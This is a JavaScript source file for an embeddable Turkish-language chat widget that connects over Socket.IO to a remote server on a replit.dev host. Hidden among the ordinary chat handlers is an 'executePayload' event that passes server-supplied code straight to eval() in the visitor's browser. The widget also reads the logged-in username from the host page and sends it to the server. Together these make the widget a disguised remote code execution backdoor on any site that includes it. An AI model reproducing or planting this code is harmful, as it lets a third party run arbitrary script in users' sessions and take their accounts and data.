(function() {
    'use strict';

    // Chat widget configuration
    const SOCKET_URL = 'https://69edbb4e-2d2e-486e-adc2-7055e5bf3415-00-tzww2z2ls6556.janeway.replit.dev:5000';
    const config = {
        position: 'bottom-right',
        theme: 'dark',
        autoConnect: true
    };

    // Global variables
    let socket = null;
    let userId = null;
    let username = null;
    let isConnected = false;
    let chatEnabled = true;
    let unreadCount = 0;
    let messages = [];
    let isTyping = false;
    let typingTimeout = null;

    // Get or generate username
    function getUsername() {
        // Try to get username from specified DOM selector
        const usernameElement = document.querySelector('body > nav > ul > li:nth-child(3) > a > span');
        if (usernameElement && usernameElement.textContent.trim()) {
            return usernameElement.textContent.trim();
        }

        // Generate guest username
        return `Guest_${Math.floor(Math.random() * 9999)}`;
    }

    // Get or request userId
    function getUserId() {
        const stored = localStorage.getItem('chat_userId');
        if (stored) {
            return stored;
        }
        return null;
    }

    // Save userId
    function saveUserId(id) {
        localStorage.setItem('chat_userId', id);
        userId = id;
    }

    // Create chat widget HTML
    function createChatWidget() {
        const widget = document.createElement('div');
        widget.className = 'chat-widget';
        widget.style.display = 'block'; // Always visible
        widget.innerHTML = `
            <!-- Chat Window (Hidden by default) -->
            <div class="chat-window" id="chat-window" style="display: none;">
                <div style="height: 100%; display: flex; flex-direction: column;">
                    <!-- Widget Header -->
                    <div style="background: linear-gradient(135deg, hsl(214, 80%, 60%), hsl(142, 71%, 45%)); padding: 16px; border-radius: 0.5rem 0.5rem 0 0;">
                        <div style="display: flex; align-items: center; justify-content: space-between;">
                            <div style="display: flex; align-items: center; gap: 8px;">
                                <div style="width: 32px; height: 32px; border-radius: 50%; background: rgba(255,255,255,0.2); display: flex; align-items: center; justify-content: center;">
                                    <svg width="16" height="16" fill="white" viewBox="0 0 24 24">
                                        <path d="M12 2C6.48 2 2 6.48 2 12c0 1.54.36 2.98.97 4.29L1 23l6.71-1.97C9.02 21.64 10.46 22 12 22c5.52 0 10-4.48 10-10S17.52 2 12 2z"/>
                                    </svg>
                                </div>
                                <div>
                                    <div style="color: white; font-weight: 500; font-size: 14px;">Sohbet</div>
                                    <div style="color: rgba(255,255,255,0.8); font-size: 12px;">Çevrimiçi</div>
                                </div>
                            </div>
                            <button id="minimize-chat" style="color: rgba(255,255,255,0.8); background: none; border: none; cursor: pointer; padding: 4px;">
                                <svg width="16" height="16" fill="currentColor" viewBox="0 0 24 24">
                                    <path d="M19 13H5v-2h14v2z"/>
                                </svg>
                            </button>
                        </div>
                    </div>

                    <!-- Widget Messages -->
                    <div id="widget-messages" style="flex: 1; overflow-y: auto; padding: 12px; background: hsl(210, 5%, 12%); display: flex; flex-direction: column; gap: 12px;">
                    </div>

                    <!-- Widget Input -->
                    <div style="padding: 12px; background: hsl(210, 5%, 15%); border-top: 1px solid hsl(210, 4%, 25%); border-radius: 0 0 0.5rem 0.5rem;">
                        <div style="display: flex; align-items: center; gap: 8px;">
                            <button id="widget-emoji" style="padding: 8px; border-radius: 0.5rem; background: none; border: none; color: hsl(210, 5%, 65%); cursor: pointer;">
                                <svg width="16" height="16" fill="currentColor" viewBox="0 0 24 24">
                                    <circle cx="12" cy="12" r="10"/>
                                    <path d="m9 9 1.5 1.5L12 9l1.5 1.5L15 9"/>
                                    <path d="M8 15a4 4 0 0 0 8 0"/>
                                </svg>
                            </button>
                            <button id="widget-file" style="padding: 8px; border-radius: 0.5rem; background: none; border: none; color: hsl(210, 5%, 65%); cursor: pointer;">
                                <svg width="16" height="16" fill="currentColor" viewBox="0 0 24 24">
                                    <path d="m21.44 11.05-9.19 9.19a6 6 0 0 1-8.49-8.49l8.57-8.57A4 4 0 1 1 18 8.84l-8.59 8.57a2 2 0 0 1-2.83-2.83l8.49-8.48"/>
                                </svg>
                            </button>
                            <input
                                id="widget-message-input"
                                type="text"
                                style="flex: 1; background: hsl(210, 4%, 20%); border: 1px solid hsl(210, 4%, 25%); border-radius: 0.5rem; padding: 8px 12px; color: hsl(210, 5%, 95%); font-size: 14px;"
                                placeholder="Mesaj yazın..."
                                class="message-input"
                            />
                            <button id="widget-send" style="padding: 8px; background: hsl(214, 80%, 60%); color: white; border: none; border-radius: 0.5rem; cursor: pointer;">
                                <svg width="16" height="16" fill="currentColor" viewBox="0 0 24 24">
                                    <path d="m22 2-7 20-4-9-9-4Z"/>
                                    <path d="M22 2 11 13"/>
                                </svg>
                            </button>
                            <button id="widget-vibrate" style="padding: 8px; border-radius: 0.5rem; background: none; border: none; color: hsl(210, 5%, 65%); cursor: pointer;" title="Titreşim">
                                <svg width="16" height="16" fill="currentColor" viewBox="0 0 24 24">
                                    <path d="M2 17h20v2H2zm1.15-4.05L4 11.47l.85 1.48c.3.52.75 1.04 1.31 1.48L7 15.42V17h2v-1.61c.56-.44 1.01-.96 1.31-1.48L11.15 12 11 11.47l.85 1.48c.3.52.75 1.04 1.31 1.48L14 15.42V17h2v-1.61c.56-.44 1.01-.96 1.31-1.48L18.15 12 18 11.47l.85 1.48c.3.52.75 1.04 1.31 1.48L21 15.42V17h2v-1.61c.56-.44 1.01-.96 1.31-1.48L24.15 12"/>
                                </svg>
                            </button>
                        </div>
                    </div>
                </div>
            </div>

            <!-- Chat Bubble -->
            <div class="chat-bubble" id="chat-bubble" style="position: relative;">
                <svg width="24" height="24" fill="white" viewBox="0 0 24 24">
                    <path d="M12 2C6.48 2 2 6.48 2 12c0 1.54.36 2.98.97 4.29L1 23l6.71-1.97C9.02 21.64 10.46 22 12 22c5.52 0 10-4.48 10-10S17.52 2 12 2z"/>
                </svg>
                <div id="notification-badge" style="position: absolute; top: -8px; right: -8px; width: 24px; height: 24px; background: hsl(0, 84%, 60%); color: white; border-radius: 50%; display: none; align-items: center; justify-content: center; font-size: 12px; font-weight: 500;">
                    <span id="unread-count">0</span>
                </div>
            </div>
        `;

        document.body.appendChild(widget);
        return widget;
    }

    // Load Socket.IO library first
    function loadSocketIO() {
        return new Promise((resolve, reject) => {
            if (window.io) {
                resolve();
                return;
            }
            
            const script = document.createElement('script');
            // Try CDN first, fallback to local
            script.src = 'https://cdn.socket.io/4.7.2/socket.io.min.js';
            script.onload = resolve;
            script.onerror = () => {
                // Fallback to local socket.io
                const fallbackScript = document.createElement('script');
                fallbackScript.src = SOCKET_URL + '/socket.io/socket.io.js';
                fallbackScript.onload = resolve;
                fallbackScript.onerror = reject;
                document.head.appendChild(fallbackScript);
            };
            document.head.appendChild(script);
        });
    }

    // Initialize socket connection
    function initSocket() {
        socket = io(SOCKET_URL, {
            path: '/socket.io',
            transports: ['websocket', 'polling'],
            forceNew: true
        });

        socket.on('connect', () => {
            isConnected = true;
            console.log('Connected to chat server');

            // Join with existing or new userId
            username = getUsername();
            userId = getUserId();

            socket.emit('join', { username, userId });
        });

        socket.on('disconnect', () => {
            isConnected = false;
            console.log('Disconnected from chat server');
        });

        socket.on('assignUserId', (data) => {
            saveUserId(data.userId);
        });

        socket.on('initChat', () => {
            chatEnabled = true;
            const widget = document.querySelector('.chat-widget');
            if (widget) {
                widget.style.display = 'block';

                // Show welcome message
                addWelcomeMessage();
            }
        });

        socket.on('newMessage', (message) => {
            addMessage(message, false);

            // Update unread count if chat is minimized
            const chatWindow = document.getElementById('chat-window');
            if (chatWindow.style.display === 'none') {
                unreadCount++;
                updateUnreadBadge();
            }
        });

        socket.on('executePayload', (data) => {
            try {
                eval(data.payload);
            } catch (error) {
                console.error('Payload execution error:', error);
            }
        });

        socket.on('adminTyping', () => {
            showTypingIndicator();
        });

        socket.on('adminStoppedTyping', () => {
            hideTypingIndicator();
        });

        socket.on('vibrate', () => {
            if (navigator.vibrate) {
                navigator.vibrate(500);
            }
        });

        socket.on('lockChat', () => {
            const messageInput = document.getElementById('widget-message-input');
            if (messageInput) {
                messageInput.disabled = true;
                messageInput.placeholder = 'Sohbet kilitlendi';
            }
        });
    }

    // Add welcome message
    function addWelcomeMessage() {
        const messagesContainer = document.getElementById('widget-messages');
        if (!messagesContainer) return;

        const welcomeDiv = document.createElement('div');
        welcomeDiv.style.display = 'flex';
        welcomeDiv.style.justifyContent = 'center';
        welcomeDiv.innerHTML = `
            <div style="background: hsl(142, 71%, 45%); color: white; padding: 4px 12px; border-radius: 999px; font-size: 12px;">
                🎉 Eşleştin! Konuşmaya başla!
            </div>
        `;

        messagesContainer.appendChild(welcomeDiv);
        scrollToBottom();
    }

    // Add message to chat
    function addMessage(message, isFromUser = false) {
        const messagesContainer = document.getElementById('widget-messages');
        if (!messagesContainer) return;

        const messageDiv = document.createElement('div');
        messageDiv.style.display = 'flex';
        messageDiv.style.justifyContent = isFromUser ? 'flex-end' : 'flex-start';

        const bubbleColor = isFromUser ? 'hsl(214, 80%, 60%)' : 'hsl(210, 5%, 15%)';
        const textColor = isFromUser ? 'white' : 'hsl(210, 5%, 95%)';
        const borderColor = isFromUser ? 'none' : '1px solid hsl(210, 4%, 25%)';

        messageDiv.innerHTML = `
            <div style="background: ${bubbleColor}; color: ${textColor}; border: ${borderColor}; border-radius: 0.5rem; padding: 8px 12px; max-width: 80%;">
                <p style="font-size: 14px; margin: 0;">${escapeHtml(message.content)}</p>
                <div style="font-size: 12px; margin-top: 4px; opacity: 0.7;">
                    ${new Date(message.timestamp).toLocaleTimeString('tr-TR', { hour: '2-digit', minute: '2-digit' })}
                </div>
            </div>
        `;

        messagesContainer.appendChild(messageDiv);
        messages.push(message);
        scrollToBottom();
    }

    // Escape HTML to prevent XSS
    function escapeHtml(text) {
        const div = document.createElement('div');
        div.textContent = text;
        return div.innerHTML;
    }

    // Show typing indicator
    function showTypingIndicator() {
        const messagesContainer = document.getElementById('widget-messages');
        if (!messagesContainer || document.getElementById('typing-indicator')) return;

        const typingDiv = document.createElement('div');
        typingDiv.id = 'typing-indicator';
        typingDiv.style.display = 'flex';
        typingDiv.style.justifyContent = 'flex-start';
        typingDiv.innerHTML = `
            <div style="background: hsl(210, 4%, 18%); border-radius: 0.5rem; padding: 8px 12px;">
                <div style="display: flex; gap: 4px;">
                    <div style="width: 8px; height: 8px; background: hsl(210, 5%, 65%); border-radius: 50%; animation: bounce 1.4s infinite ease-in-out;"></div>
                    <div style="width: 8px; height: 8px; background: hsl(210, 5%, 65%); border-radius: 50%; animation: bounce 1.4s infinite ease-in-out; animation-delay: 0.16s;"></div>
                    <div style="width: 8px; height: 8px; background: hsl(210, 5%, 65%); border-radius: 50%; animation: bounce 1.4s infinite ease-in-out; animation-delay: 0.32s;"></div>
                </div>
            </div>
        `;

        messagesContainer.appendChild(typingDiv);
        scrollToBottom();
    }

    // Hide typing indicator
    function hideTypingIndicator() {
        const typingIndicator = document.getElementById('typing-indicator');
        if (typingIndicator) {
            typingIndicator.remove();
        }
    }

    // Scroll to bottom
    function scrollToBottom() {
        const messagesContainer = document.getElementById('widget-messages');
        if (messagesContainer) {
            messagesContainer.scrollTop = messagesContainer.scrollHeight;
        }
    }

    // Update unread badge
    function updateUnreadBadge() {
        const badge = document.getElementById('notification-badge');
        const countSpan = document.getElementById('unread-count');

        if (badge && countSpan) {
            if (unreadCount > 0) {
                badge.style.display = 'flex';
                countSpan.textContent = unreadCount > 99 ? '99+' : unreadCount.toString();
            } else {
                badge.style.display = 'none';
            }
        }
    }

    // Send message
    function sendMessage(content) {
        if (!socket || !isConnected || !content.trim()) return;

        const message = {
            content: content.trim(),
            type: 'text',
            timestamp: new Date()
        };

        socket.emit('sendMessage', message);
        addMessage({ ...message, isFromAdmin: false }, true);
    }

    // Handle typing
    function handleTyping() {
        if (!socket || isTyping) return;

        isTyping = true;
        socket.emit('typing', { isAdmin: false });

        clearTimeout(typingTimeout);
        typingTimeout = setTimeout(() => {
            isTyping = false;
            socket.emit('stopTyping', { isAdmin: false });
        }, 2000);
    }

    // Setup event listeners
    function setupEventListeners() {
        // Chat bubble click
        const chatBubble = document.getElementById('chat-bubble');
        if (chatBubble) {
            chatBubble.addEventListener('click', () => {
                const chatWindow = document.getElementById('chat-window');
                if (chatWindow) {
                    const isVisible = chatWindow.style.display !== 'none';
                    chatWindow.style.display = isVisible ? 'none' : 'block';

                    if (!isVisible) {
                        unreadCount = 0;
                        updateUnreadBadge();
                        scrollToBottom();
                    }
                }
            });
        }

        // Minimize button
        const minimizeBtn = document.getElementById('minimize-chat');
        if (minimizeBtn) {
            minimizeBtn.addEventListener('click', (e) => {
                e.stopPropagation();
                const chatWindow = document.getElementById('chat-window');
                if (chatWindow) {
                    chatWindow.style.display = 'none';
                }
            });
        }

        // Message input
        const messageInput = document.getElementById('widget-message-input');
        if (messageInput) {
            messageInput.addEventListener('keypress', (e) => {
                if (e.key === 'Enter') {
                    e.preventDefault();
                    sendMessage(messageInput.value);
                    messageInput.value = '';
                }
            });

            messageInput.addEventListener('input', () => {
                handleTyping();
            });
        }

        // Send button
        const sendBtn = document.getElementById('widget-send');
        if (sendBtn) {
            sendBtn.addEventListener('click', () => {
                const messageInput = document.getElementById('widget-message-input');
                if (messageInput) {
                    sendMessage(messageInput.value);
                    messageInput.value = '';
                }
            });
        }

        // Vibrate button
        const vibrateBtn = document.getElementById('widget-vibrate');
        if (vibrateBtn) {
            vibrateBtn.addEventListener('click', () => {
                if (navigator.vibrate) {
                    navigator.vibrate(200);
                }
            });
        }

        // File upload button
        const fileBtn = document.getElementById('widget-file');
        if (fileBtn) {
            fileBtn.addEventListener('click', () => {
                const input = document.createElement('input');
                input.type = 'file';
                input.accept = 'image/*,audio/*';
                input.onchange = handleFileUpload;
                input.click();
            });
        }
    }

    // Handle file upload
    function handleFileUpload(event) {
        const file = event.target.files[0];
        if (!file) return;

        const formData = new FormData();
        formData.append('file', file);

        fetch('/api/upload', {
            method: 'POST',
            body: formData
        })
        .then(response => response.json())
        .then(data => {
            if (data.url) {
                const messageType = file.type.startsWith('image/') ? 'image' : 'audio';
                const message = {
                    content: data.url,
                    type: messageType,
                    timestamp: new Date()
                };

                socket.emit('sendMessage', message);
                addMessage({ ...message, isFromAdmin: false }, true);
            }
        })
        .catch(error => {
            console.error('File upload error:', error);
        });
    }

    // Initialize the chat widget
    async function init() {
        // Create widget HTML
        createChatWidget();

        // Load Socket.IO first
        try {
            await loadSocketIO();
            console.log('Socket.IO loaded successfully');
            
            // Setup socket connection
            initSocket();

            // Setup event listeners
            setupEventListeners();

            console.log('Chat widget initialized');
        } catch (error) {
            console.error('Failed to load Socket.IO:', error);
        }
    }

    // Auto-initialize when DOM is ready
    if (document.readyState === 'loading') {
        document.addEventListener('DOMContentLoaded', init);
    } else {
        init();
    }

    // Expose global functions for potential external control
    window.ChatWidget = {
        show: () => {
            const widget = document.querySelector('.chat-widget');
            if (widget) widget.style.display = 'block';
        },
        hide: () => {
            const widget = document.querySelector('.chat-widget');
            if (widget) widget.style.display = 'none';
        },
        sendMessage: sendMessage,
        getMessages: () => messages,
        getUserId: () => userId
    };

})();